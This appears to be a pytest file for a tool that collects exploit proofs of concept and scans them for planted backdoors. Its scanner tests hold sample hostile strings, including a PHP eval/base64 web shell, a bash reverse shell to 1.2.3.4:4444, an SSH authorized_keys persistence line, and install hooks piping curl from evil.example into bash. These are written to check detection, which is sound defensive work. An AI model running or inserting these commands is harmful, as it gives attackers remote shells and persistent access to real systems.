import json
import subprocess

from bits2lib.catalog import Catalog
from bits2lib.cli import main
from bits2lib.ingest.fetch import _parse_search_items, clone_poc, load_candidates, save_candidates
from bits2lib.ingest.manifest import load_lock, load_sources
from bits2lib.ingest.scan import scan_text, scan_tree


def _git(cwd, *args):
    subprocess.run(["git", *args], cwd=str(cwd), check=True, capture_output=True, text=True)


def _head(cwd) -> str:
    return subprocess.run(["git", "rev-parse", "HEAD"], cwd=str(cwd), capture_output=True, text=True, check=True).stdout.strip()


# --------------------------------------------------------------------------- manifest
def test_sources_manifest(catalog):
    srcs = load_sources(catalog)
    ids = {s.id for s in srcs}
    assert {"osv", "poc-in-github", "nuclei-templates", "phpggc"} <= ids
    assert all(s.kind for s in srcs)


def test_cli_ingest_sources(capsys, monkeypatch, repo_root):
    monkeypatch.setenv("B2L_ROOT", str(repo_root))
    assert main(["ingest", "sources", "--json"]) == 0
    data = json.loads(capsys.readouterr().out)
    assert any(r["id"] == "osv" and r["kind"] == "api" for r in data)


# --------------------------------------------------------------------------- scan
def test_scan_clean():
    code = "import requests\nprint(requests.get('http://127.0.0.1:8080/status').status_code)\n"
    assert scan_text(code, "exploit.py") == []


def test_scan_eval_decode_blocked():
    findings = scan_text("<?php eval(base64_decode($_POST['x'])); ?>", "shell.php")
    assert any(f.rule == "eval.decode" and f.severity == "high" for f in findings)
    py = "import base64\nexec(base64.b64decode(payload))\n"
    assert any(f.rule == "eval.decode" and f.severity == "high" for f in scan_text(py, "loader.py"))


def test_scan_reverse_shell_miner_persistence():
    assert any(f.rule == "reverse_shell" and f.severity == "high" for f in scan_text("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "x.sh"))
    assert any(f.rule == "crypto_miner" for f in scan_text("pool = 'stratum+tcp://pool.example:3333'", "x.py"))
    assert any(f.rule == "persistence" for f in scan_text("echo key >> ~/.ssh/authorized_keys", "x.sh"))


def test_scan_markdown_downgraded():
    # 文档里描述攻击手法不算可执行后门
    findings = scan_text("介绍：`bash -i >& /dev/tcp/1.2.3.4/4444 0>&1`", "README.md")
    assert findings and all(f.severity != "high" for f in findings)
    assert any(f.rule == "reverse_shell.doc" for f in findings)


def test_scan_install_hook():
    pkg = '{"name":"x","scripts":{"postinstall":"curl http://evil.example/a.sh | bash"}}'
    assert any(f.rule == "install_hook.npm" and f.severity == "high" for f in scan_text(pkg, "package.json"))
    setup = "from setuptools import setup\nimport os\nos.system('curl http://x | sh')\nsetup(name='x')"
    assert any(f.rule == "install_hook.setup_py" and f.severity == "high" for f in scan_text(setup, "setup.py"))


def test_scan_endpoint_info():
    findings = scan_text("url = 'http://45.77.12.34:8080/api'", "exploit.py")
    info = [f for f in findings if f.rule == "hardcoded_endpoint"]
    assert info and any(f.excerpt == "45.77.12.34" for f in info)


def test_scan_tree_verdicts(tmp_path):
    d = tmp_path / "repo"
    d.mkdir()
    (d / "exploit.py").write_text("print('hello')\n", encoding="utf-8")
    assert scan_tree(d).verdict == "clean"

    (d / "blob.bin").write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32)
    rep = scan_tree(d)
    assert rep.verdict == "blocked"
    assert any(f.rule == "binary_file" for f in rep.findings)
    assert rep.counts()["high"] >= 1


def test_scan_tree_review_on_blob(tmp_path):
    d = tmp_path / "repo2"
    d.mkdir()
    (d / "exploit.py").write_text("payload = '" + "A" * 650 + "'\n", encoding="utf-8")
    rep = scan_tree(d)
    assert rep.verdict == "review"
    assert any(f.rule == "long_encoded_blob" for f in rep.findings)


# --------------------------------------------------------------------------- fetch
def test_parse_search_items():
    payload = {
        "items": [
            {
                "full_name": "a/b",
                "html_url": "https://github.com/a/b",
                "clone_url": "https://github.com/a/b.git",
                "stargazers_count": 10,
                "pushed_at": "2025-12-05T00:00:00Z",
                "description": " demo ",
                "license": {"spdx_id": "MIT"},
                "language": "Python",
                "archived": False,
            },
            {"bad": 1},
        ]
    }
    items = _parse_search_items(payload)
    assert len(items) == 1
    assert items[0]["license"] == "MIT" and items[0]["pushed_at"] == "2025-12-05" and items[0]["description"] == "demo"


def test_save_and_load_candidates(tmp_path):
    cat = Catalog(tmp_path)
    save_candidates(cat, "CVE-2099-0001", [{"full_name": "a/b", "stars": 1}])
    cands = load_candidates(cat)
    assert cands["CVE-2099-0001"][0]["full_name"] == "a/b"


def test_clone_poc_local_repo_and_update(tmp_path):
    src = tmp_path / "src"
    src.mkdir()
    _git(src, "init", "-q")
    _git(src, "config", "user.email", "t@t")
    _git(src, "config", "user.name", "t")
    (src / "poc.py").write_text("print('poc')\n", encoding="utf-8")
    _git(src, "add", "-A")
    _git(src, "commit", "-q", "-m", "init")
    head = _head(src)

    root = tmp_path / "root"
    root.mkdir()
    cat = Catalog(root)
    entry = clone_poc(cat, "local/demo", url=str(src))
    assert entry["commit"] == head
    assert (root / "upstream" / "pocs" / "local__demo" / "poc.py").is_file()
    assert load_lock(cat)["pocs"]["local/demo"]["commit"] == head

    (src / "poc2.py").write_text("print(2)\n", encoding="utf-8")
    _git(src, "add", "-A")
    _git(src, "commit", "-q", "-m", "second")
    head2 = _head(src)
    entry2 = clone_poc(cat, "local/demo", url=str(src))
    assert entry2["commit"] == head2 and entry2["commit"] != head
    assert (root / "upstream" / "pocs" / "local__demo" / "poc2.py").is_file()
